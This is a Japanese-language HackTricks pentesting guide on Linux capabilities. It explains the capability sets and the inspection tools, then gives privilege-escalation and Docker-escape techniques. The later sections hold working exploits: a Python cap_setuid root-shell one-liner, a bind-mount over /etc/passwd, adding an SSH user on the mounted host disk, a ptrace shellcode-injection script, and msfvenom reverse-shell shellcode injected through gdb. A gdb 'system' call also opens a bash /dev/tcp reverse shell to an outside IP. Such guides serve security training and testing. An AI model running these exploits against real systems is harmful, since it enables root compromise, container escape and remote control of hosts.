# <span class="translation-source-anchor" id="linux-capabilities"></span>Linuxケイパビリティ

{{#include ../../banners/hacktricks-training.md}}

Linuxケイパビリティは**root権限を、個別の小さな単位に分割**し、プロセスがその一部だけを持てるようにします。これにより、不必要にroot権限をすべて付与せずに済み、リスクを最小限に抑えられます。<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[14]](#references)</sup>

### <span class="translation-source-anchor" id="the-problem"></span>問題点：

- 通常のユーザーには、rawソケットのオープンや1024未満のインターネットポートへのバインドといった操作に対する権限がありません。ケイパビリティを使えば、root権限をすべて与えるのではなく、必要な操作だけを許可できます。<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="capability-sets"></span>ケイパビリティセット：

Linuxでは、これらのケイパビリティセットがスレッドごとに公開されており、プロセスが資格情報を変更したりファイルを実行したりするときに、カーネルがその制約を適用します。<sup>[[14]](#references)</sup>

1. **継承可能（CapInh）**：

   - **目的**：実行するファイルに対応する継承可能なファイルケイパビリティがある場合、`execve()`後に許可セットへ加わる可能性のあるケイパビリティを示します。
   - **機能**：スレッドの継承可能セットは`execve()`をまたいで保持されますが、それだけでケイパビリティが有効になるわけではありません。
   - **制限**：このセットへのケイパビリティの追加は、許可セットと上限セットによる制約を受けます。<sup>[[14]](#references)</sup>

2. **有効（CapEff）**：

   - **目的**：プロセスがその時点で実際に使用しているケイパビリティを表します。
   - **機能**：さまざまな操作の許可をカーネルが判断する際に確認するケイパビリティのセットです。ファイルの場合、このセットは、そのファイルの許可ケイパビリティを有効なものとして扱うかどうかを示すフラグになり得ます。
   - **重要性**：有効セットは、即時の権限チェックに不可欠であり、プロセスが使用できるアクティブなケイパビリティセットとして機能します。

3. **許可（CapPrm）**：

   - **目的**：プロセスが保持できるケイパビリティの最大セットを定義します。
   - **機能**：プロセスは許可セットからケイパビリティを有効セットへ移すことで、そのケイパビリティを使用できるようになります。また、許可セットからケイパビリティを削除することもできます。
   - **境界**：このセットからケイパビリティを削除すると、それを付与するファイルを実行するか、別の特権遷移が発生しない限り、通常は復元できません。<sup>[[14]](#references)</sup>

4. **上限（CapBnd）**：

   - **目的**：`execve()`中にファイルからプロセスが獲得できるケイパビリティと、継承可能セットに追加できるケイパビリティを制限します。
   - **機能**：このセットは`fork()`後の子プロセスに継承され、`execve()`をまたいで保持されます。呼び出し元が`CAP_SETPCAP`を持つ場合、このセットからケイパビリティを削除できます。
   - **用途**：このセットから不要なケイパビリティを削除すると、後から獲得できる権限を制限できます。<sup>[[14]](#references)</sup>

5. **アンビエント（CapAmb）**：
   - **目的**：非特権プログラムを`execve()`で実行した後も、選択したケイパビリティを許可済みかつ有効な状態に保ちます。
   - **機能**：実行されたファイルが特権ファイルでない場合、アンビエント機能は新しい許可セットと実効セットに追加されます。
   - **制限**：機能がアンビエント機能となるのは、許可セットと継承可能セットの両方に含まれている間だけです。set-user-ID/set-group-ID ファイル、または機能が設定されたファイルを実行すると、アンビエントセットはクリアされます。<sup>[[8]](#references)[[9]](#references)[[14]](#references)</sup>

## <span class="translation-source-anchor" id="processes--binaries-capabilities"></span>プロセスとバイナリの機能

### <span class="translation-source-anchor" id="processes-capabilities"></span>プロセスの機能

特定のプロセスの機能を確認するには、/proc ディレクトリ内の **status** ファイルを使用します。より詳細な情報が得られるので、ここでは Linux の機能に関する情報だけに絞りましょう。\
実行中のすべてのプロセスでは機能情報がスレッドごとに保持される一方、ファイルの機能は拡張属性 `security.capability` に格納されることに注意してください。<sup>[[14]](#references)[[15]](#references)</sup>

機能の定義は /usr/include/linux/capability.h で確認できます。

現在のプロセスの機能は `cat /proc/self/status` または `capsh --print` で、他のプロセスの機能は `/proc/<pid>/status` で確認できます。<sup>[[15]](#references)[[26]](#references)</sup>

```bash
cat /proc/1234/status | grep Cap
cat /proc/$$/status | grep Cap #This will print the capabilities of the current process
```

ほとんどのシステムでは、このコマンドによって機能を示す5行が表示されます。<sup>[[15]](#references)</sup>

- CapInh = 継承された機能
- CapPrm = 許可された機能
- CapEff = 実効機能
- CapBnd = 境界セット
- CapAmb = アンビエント機能セット

```bash
#These are the typical capabilities of a root owned process (all)
CapInh: 0000000000000000
CapPrm: 0000003fffffffff
CapEff: 0000003fffffffff
CapBnd: 0000003fffffffff
CapAmb: 0000000000000000
```

これらの16進数は、そのままでは意味が分かりません。`capsh` ユーティリティを使えば、機能名に変換できます。<sup>[[26]](#references)</sup>

```bash
capsh --decode=0000003fffffffff
0x0000003fffffffff=cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,37
```

では、`ping` が使用する**機能**を確認しましょう：

```bash
cat /proc/9491/status | grep Cap
CapInh:    0000000000000000
CapPrm:    0000000000003000
CapEff:    0000000000000000
CapBnd:    0000003fffffffff
CapAmb:    0000000000000000

capsh --decode=0000000000003000
0x0000000000003000=cap_net_admin,cap_net_raw
```

これでも確認できますが、もっと簡単な方法があります。実行中のプロセスの機能を確認するには、**getpcaps** ツールの後にプロセス ID（PID）を指定します。複数のプロセス ID をリストで渡すこともできます。<sup>[[22]](#references)</sup>

```bash
getpcaps 1234
```

ネットワークをスニッフィングできるように、バイナリに `cap_net_admin` と `cap_net_raw` を付与した後の `tcpdump` の機能を確認しましょう（`tcpdump` はプロセス 9562 として実行中です）。<sup>[[22]](#references)[[25]](#references)</sup>

```bash
#The following command give tcpdump the needed capabilities to sniff traffic
$ setcap cap_net_raw,cap_net_admin=eip /usr/sbin/tcpdump

$ getpcaps 9562
Capabilities for `9562': = cap_net_admin,cap_net_raw+ep

$ cat /proc/9562/status | grep Cap
CapInh:    0000000000000000
CapPrm:    0000000000003000
CapEff:    0000000000003000
CapBnd:    0000003fffffffff
CapAmb:    0000000000000000

$ capsh --decode=0000000000003000
0x0000000000003000=cap_net_admin,cap_net_raw
```

ご覧のとおり、機能はプロセスを調べる2つの方法で得られる結果と一致しています。`getpcaps` ツールは libcap を使って対象プロセスの機能を照会し、それらをテキスト形式で表示します。PID は1つ以上指定できます。<sup>[[22]](#references)</sup>

### <span class="translation-source-anchor" id="binaries-capabilities"></span>バイナリの機能

バイナリには、実行時に適用されるファイル機能を設定できます。たとえば、`ping` バイナリには `cap_net_raw` 機能が設定されている場合があります。<sup>[[14]](#references)</sup>

```bash
getcap /usr/bin/ping
/usr/bin/ping = cap_net_raw+ep
```

`getcap -r` を使って、**機能が設定されたバイナリを検索**できます。<sup>[[23]](#references)</sup>

```bash
getcap -r / 2>/dev/null
```

### <span class="translation-source-anchor" id="dropping-capabilities-with-capsh"></span>capsh を使って機能を削除する

有効なバウンディングセットから `CAP_NET_RAW` を削除すると、このケイパビリティを必要とするプログラムは、以後それを使用できなくなります。<sup>[[26]](#references)</sup>

```bash
capsh --drop=cap_net_raw --print -- -c "tcpdump"
```

_capsh_ の出力だけでなく、_tcpdump_ コマンド自体もエラーを出すはずです。

> /bin/bash: /usr/sbin/tcpdump: 操作は許可されていません

このエラーは、バウンディングセットから `CAP_NET_RAW` が削除された後、`tcpdump` が要求されたファイルケイパビリティで実行できないことを示しています。

### <span class="translation-source-anchor" id="remove-capabilities"></span>ケイパビリティの削除

`setcap -r` を使うと、ファイルのケイパビリティを削除できます。<sup>[[25]](#references)</sup>

```bash
setcap -r </path/to/binary>
```

## <span class="translation-source-anchor" id="user-capabilities"></span>ユーザーのケイパビリティ

Linux はログインユーザーにファイルケイパビリティを直接割り当てません。ただし、`pam_cap` PAM モジュールを使うと、認証済みセッションに継承可能なケイパビリティを設定できます。その設定には `/etc/security/capability.conf` を使用します。<sup>[[16]](#references)</sup>各エントリーでは、カンマ区切りのケイパビリティ名または番号を、1 人以上のユーザー名に割り当てます。<sup>[[17]](#references)</sup>
ファイルの例：

```bash
# Simple
cap_sys_ptrace               developer
cap_net_raw                  user1

# Multiple capablities
cap_net_admin,cap_net_raw    jrnetadmin
# Identical, but with numeric values
12,13                        jrnetadmin

# Combining names and numerics
cap_sys_admin,22,25          jrsysadmin
```

## <span class="translation-source-anchor" id="environment-capabilities"></span>環境のケイパビリティ

以下のプログラムをコンパイルすると、**ケイパビリティを提供する環境内で bash シェルを起動**できます。<sup>[[14]](#references)</sup>

```c:ambient.c
/*
 * Test program for the ambient capabilities
 *
 * compile using:
 * gcc -Wl,--no-as-needed -lcap-ng -o ambient ambient.c
 * Set effective, inherited and permitted capabilities to the compiled binary
 * sudo setcap cap_setpcap,cap_net_raw,cap_net_admin,cap_sys_nice+eip ambient
 *
 * To get a shell with additional caps that can be inherited do:
 *
 * ./ambient /bin/bash
 */

#include <stdlib.h>
#include <stdio.h>
#include <string.h>
#include <errno.h>
#include <sys/prctl.h>
#include <linux/capability.h>
#include <cap-ng.h>

static void set_ambient_cap(int cap) {
  int rc;
  capng_get_caps_process();
  rc = capng_update(CAPNG_ADD, CAPNG_INHERITABLE, cap);
  if (rc) {
    printf("Cannot add inheritable cap\n");
    exit(2);
  }
  capng_apply(CAPNG_SELECT_CAPS);
  /* Note the two 0s at the end. Kernel checks for these */
  if (prctl(PR_CAP_AMBIENT, PR_CAP_AMBIENT_RAISE, cap, 0, 0)) {
    perror("Cannot set cap");
    exit(1);
  }
}
void usage(const char * me) {
  printf("Usage: %s [-c caps] new-program new-args\n", me);
  exit(1);
}
int default_caplist[] = {
  CAP_NET_RAW,
  CAP_NET_ADMIN,
  CAP_SYS_NICE,
  -1
};
int * get_caplist(const char * arg) {
  int i = 1;
  int * list = NULL;
  char * dup = strdup(arg), * tok;
  for (tok = strtok(dup, ","); tok; tok = strtok(NULL, ",")) {
    list = realloc(list, (i + 1) * sizeof(int));
    if (!list) {
      perror("out of memory");
      exit(1);
    }
    list[i - 1] = atoi(tok);
    list[i] = -1;
    i++;
  }
  return list;
}
int main(int argc, char ** argv) {
  int rc, i, gotcaps = 0;
  int * caplist = NULL;
  int index = 1; // argv index for cmd to start
  if (argc < 2)
    usage(argv[0]);
  if (strcmp(argv[1], "-c") == 0) {
    if (argc <= 3) {
      usage(argv[0]);
    }
    caplist = get_caplist(argv[2]);
    index = 3;
  }
  if (!caplist) {
    caplist = (int * ) default_caplist;
  }
  for (i = 0; caplist[i] != -1; i++) {
    printf("adding %d to ambient list\n", caplist[i]);
    set_ambient_cap(caplist[i]);
  }
  printf("Ambient forking shell\n");
  if (execv(argv[index], argv + index))
    perror("Cannot exec");
  return 0;
}
```

```bash
gcc -Wl,--no-as-needed -lcap-ng -o ambient ambient.c
sudo setcap cap_setpcap,cap_net_raw,cap_net_admin,cap_sys_nice+eip ambient
./ambient /bin/bash
```

**コンパイルしたアンビエントバイナリによって実行された bash**内では、**新しいケイパビリティ**を確認できます（通常のユーザーは「current」セクションにケイパビリティを持ちません）。<sup>[[14]](#references)</sup>

```bash
capsh --print
Current: = cap_net_admin,cap_net_raw,cap_sys_nice+eip
```

> [!CAUTION]
> **追加できるのは、許可セットと継承可能セットの両方に含まれる**ケイパビリティだけです。<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="capability-awarecapability-dumb-binaries"></span>ケイパビリティ対応バイナリ／ケイパビリティ非対応バイナリ

ケイパビリティ非対応バイナリとは、ファイルケイパビリティを持ちながら、それを管理するために libcap を使用しないプログラムです。ファイルの effective ビットが設定されている場合、カーネルはファイルの許可ケイパビリティをプロセスの effective セットで有効にします。プロセスが許可ケイパビリティをすべて取得できなかった場合、実行に失敗することがあります。<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="service-capabilities"></span>サービスのケイパビリティ

root として実行されるシステムサービスは、実行環境による制限がなければ、広範なケイパビリティを保持することがあります。systemd のユニットでは、`User=` でサービスユーザーを指定し、`AmbientCapabilities=` で実行プロセスのアンビエントセットに名前付きのケイパビリティを追加します。<sup>[[18]](#references)</sup>

```bash
[Service]
User=bob
AmbientCapabilities=CAP_NET_BIND_SERVICE
```

## <span class="translation-source-anchor" id="capabilities-in-docker-containers"></span>Docker コンテナ内のケイパビリティ

Docker は既定のケイパビリティセットでコンテナを起動します。このセットは `--cap-add` と `--cap-drop` で変更できます。コンテナの例は `amicontained` で調べられます。<sup>[[19]](#references)[[24]](#references)</sup>

```bash
docker run --rm -it  r.j3ss.co/amicontained bash
Capabilities:
	BOUNDING -> chown dac_override fowner fsetid kill setgid setuid setpcap net_bind_service net_raw sys_chroot mknod audit_write setfcap

# Add a capabilities
docker run --rm -it --cap-add=SYS_ADMIN r.j3ss.co/amicontained bash

# Add all capabilities
docker run --rm -it --cap-add=ALL r.j3ss.co/amicontained bash

# Remove all and add only one
docker run --rm -it  --cap-drop=ALL --cap-add=SYS_PTRACE r.j3ss.co/amicontained bash
```

## <span class="translation-source-anchor" id="privesccontainer-escape"></span>権限昇格／コンテナ脱出

ケイパビリティは、（たとえば chroot の設定やソケットへのバインドなどの）特権操作を行った後に、**自分のプロセスを制限したい場合**に役立ちます。しかし、悪意のあるコマンドや引数を渡すことで悪用され、それらが root として実行される可能性があります。<sup>[[2]](#references)</sup>

`setcap` を使ってプログラムにファイルケイパビリティを設定し、`getcap` で確認できます。<sup>[[23]](#references)[[25]](#references)</sup>

```bash
#Set Capability
setcap cap_net_raw+ep /sbin/ping

#Get Capability
getcap /sbin/ping
/sbin/ping = cap_net_raw+ep
```

ファイルケイパビリティのテキスト表記では、`+ep`は指定したケイパビリティを有効セットと許可セットに追加し、`-`は選択したフラグを解除します。<sup>[[21]](#references)</sup>

ケイパビリティが設定されたプログラムをシステム内またはフォルダー内で特定するには、`getcap -r`を使用します。<sup>[[23]](#references)</sup>

```bash
getcap -r / 2>/dev/null
```

### <span class="translation-source-anchor" id="exploitation-example"></span>悪用の例

次の例では、バイナリ`/usr/bin/python2.6`に権限昇格につながる脆弱性が見つかっています。

```bash
setcap cap_setuid+ep /usr/bin/python2.7
/usr/bin/python2.7 = cap_setuid+ep

#Exploit
/usr/bin/python2.7 -c 'import os; os.setuid(0); os.system("/bin/bash");'
```

`tcpdump`で**すべてのユーザーがパケットを盗聴できるようにする**ために必要な**ケイパビリティ**：

```bash
setcap cap_net_raw,cap_net_admin=eip /usr/sbin/tcpdump
getcap /usr/sbin/tcpdump
/usr/sbin/tcpdump = cap_net_admin,cap_net_raw+eip
```

### <span class="translation-source-anchor" id="the-special-case-of-an-omitted-capability-name"></span>ケイパビリティ名を省略した場合の特別なケース

libcapのテキスト形式では、`getcap myelf`の結果が`myelf =ep`であれば、**すべてのケイパビリティ**が有効および許可としてマークされていることを意味します。ただし、実行プロセスのバウンディングセット、ユーザー名前空間、その他の実行制限が適用されます。空のファイルケイパビリティセットは`myelf =`（`e`も`p`もなし）で表されます。これはケイパビリティ属性のないファイルとは異なります。`=ep`が設定されたファイルだけでは、プロセスのUIDがrootに変わることはありません。ただし、`CAP_DAC_READ_SEARCH`または`CAP_DAC_OVERRIDE`を使用できるプログラムは、Unix UIDでは通常読み取れないファイルを読み取れる場合があります。入力オプションを特権的なファイル読み取り経路として扱う前に、実際の実行ファイルのモード、名前空間、有効なケイパビリティを確認してください。libcapの[ケイパビリティのテキスト形式](https://man7.org/linux/man-pages/man7/cap_text_formats.7.html)と[空値の動作](https://man7.org/linux/man-pages/man8/getcap.8.html)を参照してください。<sup>[[14]](#references)</sup>

## CAP_SYS_ADMIN

**[`CAP_SYS_ADMIN`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** は、デバイスのマウントやカーネル機能の操作など、幅広い**管理者権限**を持つため、Linuxの非常に強力なケイパビリティであり、しばしばrootに近い権限と同等に扱われます。システム全体をシミュレートするコンテナには不可欠ですが、**`CAP_SYS_ADMIN`は重大なセキュリティ上の課題をもたらします**。特にコンテナ環境では、権限昇格やシステム侵害につながる可能性があります。したがって、その使用には厳格なセキュリティ評価と慎重な管理が必要です。攻撃対象領域を最小限に抑えるため、最小権限の**原則**に従い、アプリケーション専用コンテナではこのケイパビリティを削除することを強く推奨します。<sup>[[14]](#references)</sup>

名前空間を切り替える場合は対象が重要です。`setns()`は、ターゲットを所有するユーザー名前空間に対して`CAP_SYS_ADMIN`を確認します。マウント名前空間に入るには、呼び出し元のユーザー名前空間で`CAP_SYS_CHROOT`も必要です。したがって、プライベートな再マッピング済みユーザー名前空間内でのみ保持されているケイパビリティでは、初期ホスト名前空間へ任意に入ることはできません。<sup>[[14]](#references)</sup>

**バイナリを使った例**

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_admin+ep
```

Pythonを使うと、変更した _passwd_ ファイルを実際の _passwd_ ファイルに重ねてマウントできます。

```bash
cp /etc/passwd ./ #Create a copy of the passwd file
openssl passwd -1 -salt abc password #Get hash of "password"
vim ./passwd #Change roots passwords of the fake passwd file
```

最後に、変更した`passwd`ファイルを`/etc/passwd`に**マウント**します。

```python
from ctypes import *
libc = CDLL("libc.so.6")
libc.mount.argtypes = (c_char_p, c_char_p, c_char_p, c_ulong, c_char_p)
MS_BIND = 4096
source = b"/path/to/fake/passwd"
target = b"/etc/passwd"
filesystemtype = b"none"
options = b"rw"
mountflags = MS_BIND
libc.mount(source, target, filesystemtype, mountflags, options)
```

これで、パスワード「password」を使ってrootとして **`su`できます**。

**環境を使った例（Dockerからの脱出）**

Dockerコンテナ内で有効になっているケイパビリティは、次の方法で確認できます。

```
capsh --print
Current: = cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,cap_audit_read+ep
Bounding set =cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,cap_audit_read
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

前の出力を見ると、SYS_ADMIN ケイパビリティが有効になっていることがわかります。<sup>[[14]](#references)</sup>

- **マウント**

適切なデバイスおよび名前空間へのアクセスがあれば、Docker コンテナから**ホストディスクをマウントして、その内容にアクセス**できる可能性があります。デバイスノードは実際のホストデバイスを表している必要があり、デバイス cgroup でそのデバイスへのアクセスが許可されていなければなりません。また、ブロックベースのファイルシステムをマウントするには、初期ユーザー名前空間で `CAP_SYS_ADMIN` が必要です。<sup>[[14]](#references)</sup>

```bash
lsblk -o NAME,PATH,TYPE,SIZE,FSTYPE,MOUNTPOINTS
node_root_device=/dev/sda1 # Replace with the validated filesystem partition or LV.
mkdir -p /mnt/host
mount -o ro "${node_root_device}" /mnt/host
cat /mnt/host/etc/hostname
umount /mnt/host
```

- **完全なアクセス**

前の方法では、ホストディスクにアクセスできました。\
ホストで **ssh** サーバーが稼働している場合は、**マウントしたディスク内にユーザーを作成**し、SSH 経由でアクセスできます。<sup>[[14]](#references)</sup>

```bash
#Like in the example before, the first step is to mount the docker host disk
node_root_device=/dev/sda1
mount "${node_root_device}" /mnt/host

#Then, search for open ports inside the docker host
nc -v -n -w2 -z 172.17.0.1 1-65535
(UNKNOWN) [172.17.0.1] 2222 (?) open

#Finally, create a new user inside the docker host and use it to access via SSH
chroot /mnt/host adduser john
ssh john@172.17.0.1 -p 2222
```

`/mnt/host` 以下で直接読み書きできる時点で、すでにホストのファイルシステムにアクセスできています。最後の `chroot` はパス名を扱いやすくするだけのもので、さらに `CAP_SYS_CHROOT` も必要です。ホストからの脱出を可能にする手順ではありません。

## CAP_SYS_PTRACE

`CAP_SYS_PTRACE` があれば、プロセスは自身の PID 名前空間で可視な他のプロセスをトレースして調査できます。Docker コンテナからホストのプロセスを対象にするには、`--pid=host` でホストの PID 名前空間を共有する（または対象プロセスを含む名前空間に参加する）必要があります。<sup>[[14]](#references)[[20]](#references)</sup>

**[`CAP_SYS_PTRACE`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** を使うと、`ptrace(2)` が提供するデバッグおよびシステムコールのトレース機能や、`process_vm_readv(2)`、`process_vm_writev(2)` などのプロセス間メモリーアクセス用の呼び出しを利用できます。診断や監視には強力ですが、`CAP_SYS_PTRACE` が `ptrace(2)` に対する seccomp フィルターなどの制限策なしで有効になっていると、システムのセキュリティを大きく損なうおそれがあります。具体的には、seccomp が課す制限など、他のセキュリティ制限を回避するために悪用される可能性があります。これは、[このような概念実証（PoC）](https://gist.github.com/thejh/8346f47e359adecd1d53)で示されています。<sup>[[10]](#references)</sup>

**バイナリを使った例（python）**

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_ptrace+ep
```

```python
import ctypes
import sys
import struct
# Macros defined in <sys/ptrace.h>
# https://code.woboq.org/qt5/include/sys/ptrace.h.html
PTRACE_POKETEXT = 4
PTRACE_GETREGS = 12
PTRACE_SETREGS = 13
PTRACE_ATTACH = 16
PTRACE_DETACH = 17
# Structure defined in <sys/user.h>
# https://code.woboq.org/qt5/include/sys/user.h.html#user_regs_struct
class user_regs_struct(ctypes.Structure):
    _fields_ = [
        ("r15", ctypes.c_ulonglong),
        ("r14", ctypes.c_ulonglong),
        ("r13", ctypes.c_ulonglong),
        ("r12", ctypes.c_ulonglong),
        ("rbp", ctypes.c_ulonglong),
        ("rbx", ctypes.c_ulonglong),
        ("r11", ctypes.c_ulonglong),
        ("r10", ctypes.c_ulonglong),
        ("r9", ctypes.c_ulonglong),
        ("r8", ctypes.c_ulonglong),
        ("rax", ctypes.c_ulonglong),
        ("rcx", ctypes.c_ulonglong),
        ("rdx", ctypes.c_ulonglong),
        ("rsi", ctypes.c_ulonglong),
        ("rdi", ctypes.c_ulonglong),
        ("orig_rax", ctypes.c_ulonglong),
        ("rip", ctypes.c_ulonglong),
        ("cs", ctypes.c_ulonglong),
        ("eflags", ctypes.c_ulonglong),
        ("rsp", ctypes.c_ulonglong),
        ("ss", ctypes.c_ulonglong),
        ("fs_base", ctypes.c_ulonglong),
        ("gs_base", ctypes.c_ulonglong),
        ("ds", ctypes.c_ulonglong),
        ("es", ctypes.c_ulonglong),
        ("fs", ctypes.c_ulonglong),
        ("gs", ctypes.c_ulonglong),
    ]

libc = ctypes.CDLL("libc.so.6")

pid=int(sys.argv[1])

# Define argument type and respone type.
libc.ptrace.argtypes = [ctypes.c_uint64, ctypes.c_uint64, ctypes.c_void_p, ctypes.c_void_p]
libc.ptrace.restype = ctypes.c_uint64

# Attach to the process
libc.ptrace(PTRACE_ATTACH, pid, None, None)
registers=user_regs_struct()

# Retrieve the value stored in registers
libc.ptrace(PTRACE_GETREGS, pid, None, ctypes.byref(registers))
print("Instruction Pointer: " + hex(registers.rip))
print("Injecting Shellcode at: " + hex(registers.rip))

# Shell code copied from exploit db. https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c
shellcode = "\x48\x31\xc0\x48\x31\xd2\x48\x31\xf6\xff\xc6\x6a\x29\x58\x6a\x02\x5f\x0f\x05\x48\x97\x6a\x02\x66\xc7\x44\x24\x02\x15\xe0\x54\x5e\x52\x6a\x31\x58\x6a\x10\x5a\x0f\x05\x5e\x6a\x32\x58\x0f\x05\x6a\x2b\x58\x0f\x05\x48\x97\x6a\x03\x5e\xff\xce\xb0\x21\x0f\x05\x75\xf8\xf7\xe6\x52\x48\xbb\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x53\x48\x8d\x3c\x24\xb0\x3b\x0f\x05"

# Inject the shellcode into the running process byte by byte.
for i in xrange(0,len(shellcode),4):
    # Convert the byte to little endian.
    shellcode_byte_int=int(shellcode[i:4+i].encode('hex'),16)
    shellcode_byte_little_endian=struct.pack("<I", shellcode_byte_int).rstrip('\x00').encode('hex')
    shellcode_byte=int(shellcode_byte_little_endian,16)

    # Inject the byte.
    libc.ptrace(PTRACE_POKETEXT, pid, ctypes.c_void_p(registers.rip+i),shellcode_byte)

print("Shellcode Injected!!")

# Modify the instuction pointer
registers.rip=registers.rip+2

# Set the registers
libc.ptrace(PTRACE_SETREGS, pid, None, ctypes.byref(registers))
print("Final Instruction Pointer: " + hex(registers.rip))

# Detach from the process.
libc.ptrace(PTRACE_DETACH, pid, None, None)
```

**バイナリを使った例（gdb）**

`ptrace` ケイパビリティを持つ `gdb`:

```
/usr/bin/gdb = cap_sys_ptrace+ep
```

デバッガにケイパビリティがある場合、それは調査の手掛かりにすぎません。現在のプロセスがその特定のファイルを実行できるか（グループ権限や ACL 権限を含む）、実行後に `CAP_SYS_PTRACE` が有効になるか、同じ PID 名前空間内で、より高い権限を持つ対象プロセスが可視で、アタッチ可能かを確認してください。`no_new_privs`、`nosuid` マウント、ケイパビリティの bounding set、Yama、seccomp、または LSM によって結果が変わることがあります。[`capabilities(7)`](https://man7.org/linux/man-pages/man7/capabilities.7.html) と [カーネルの Yama ドキュメント](https://docs.kernel.org/admin-guide/LSM/Yama.html)を参照してください。対象プロセスにアタッチせずに、ファイルやプロセスのメタデータを列挙します。

msfvenom でシェルコードを作成し、gdb 経由でメモリーに注入します

```python
# msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.14.11 LPORT=9001 -f py -o revshell.py
buf =  b""
buf += b"\x6a\x29\x58\x99\x6a\x02\x5f\x6a\x01\x5e\x0f\x05"
buf += b"\x48\x97\x48\xb9\x02\x00\x23\x29\x0a\x0a\x0e\x0b"
buf += b"\x51\x48\x89\xe6\x6a\x10\x5a\x6a\x2a\x58\x0f\x05"
buf += b"\x6a\x03\x5e\x48\xff\xce\x6a\x21\x58\x0f\x05\x75"
buf += b"\xf6\x6a\x3b\x58\x99\x48\xbb\x2f\x62\x69\x6e\x2f"
buf += b"\x73\x68\x00\x53\x48\x89\xe7\x52\x57\x48\x89\xe6"
buf += b"\x0f\x05"

# Divisible by 8
payload = b"\x90" * (-len(buf) % 8) + buf

# Change endianess and print gdb lines to load the shellcode in RIP directly
for i in range(0, len(buf), 8):
	chunk = payload[i:i+8][::-1]
	chunks = "0x"
	for byte in chunk:
		chunks += f"{byte:02x}"

	print(f"set {{long}}($rip+{i}) = {chunks}")
```

gdb で root プロセスをデバッグし、先ほど生成した gdb の行をコピーして貼り付けます:

```bash
# Let's write the commands to a file
echo 'set {long}($rip+0) = 0x296a909090909090
set {long}($rip+8) = 0x5e016a5f026a9958
set {long}($rip+16) = 0x0002b9489748050f
set {long}($rip+24) = 0x48510b0e0a0a2923
set {long}($rip+32) = 0x582a6a5a106ae689
set {long}($rip+40) = 0xceff485e036a050f
set {long}($rip+48) = 0x6af675050f58216a
set {long}($rip+56) = 0x69622fbb4899583b
set {long}($rip+64) = 0x8948530068732f6e
set {long}($rip+72) = 0x050fe689485752e7
c' > commands.gdb
# In this case there was a sleep run by root
## NOTE that the process you abuse will die after the shellcode
/usr/bin/gdb -p $(pgrep sleep)
[...]
(gdb) source commands.gdb
Continuing.
process 207009 is executing new program: /usr/bin/dash
[...]
```

**環境を使った例（Docker からの脱出）—gdb の別の悪用方法**

**GDB** がインストールされている場合（または、たとえば `apk add gdb` や `apt install gdb` でインストールできる場合）、**可視なホストプロセスをデバッグ**して、`system` 関数を呼び出させることができます。これには、対象のユーザー名前空間で有効な `CAP_SYS_PTRACE` と、ホストの PID を参照できることが必要です。`CAP_SYS_ADMIN` は**必要ありません**。Yama、ダンプ不可状態、seccomp、および LSM ポリシーによって、アタッチが阻止される場合もあります。

```bash
gdb -p 1234
(gdb) call (void)system("ls")
(gdb) call (void)system("sleep 5")
(gdb) call (void)system("bash -c 'bash -i >& /dev/tcp/192.168.115.135/5656 0>&1'")
```

実行されたコマンドの出力は確認できませんが、そのプロセスによって実行されます（そのため、リバースシェルを取得します）。

> [!WARNING]
> 「現在のコンテキストにシンボル "system" がありません」というエラーが表示された場合は、gdb 経由でプログラムにシェルコードを読み込む前の例を確認してください。

**環境を使った例（Docker ブレイクアウト）- シェルコードのインジェクション**

Docker コンテナ内で有効になっているケイパビリティは、次のコマンドで確認できます。

```bash
capsh --print
Current: = cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_sys_ptrace,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_sys_ptrace,cap_mknod,cap_audit_write,cap_setfcap
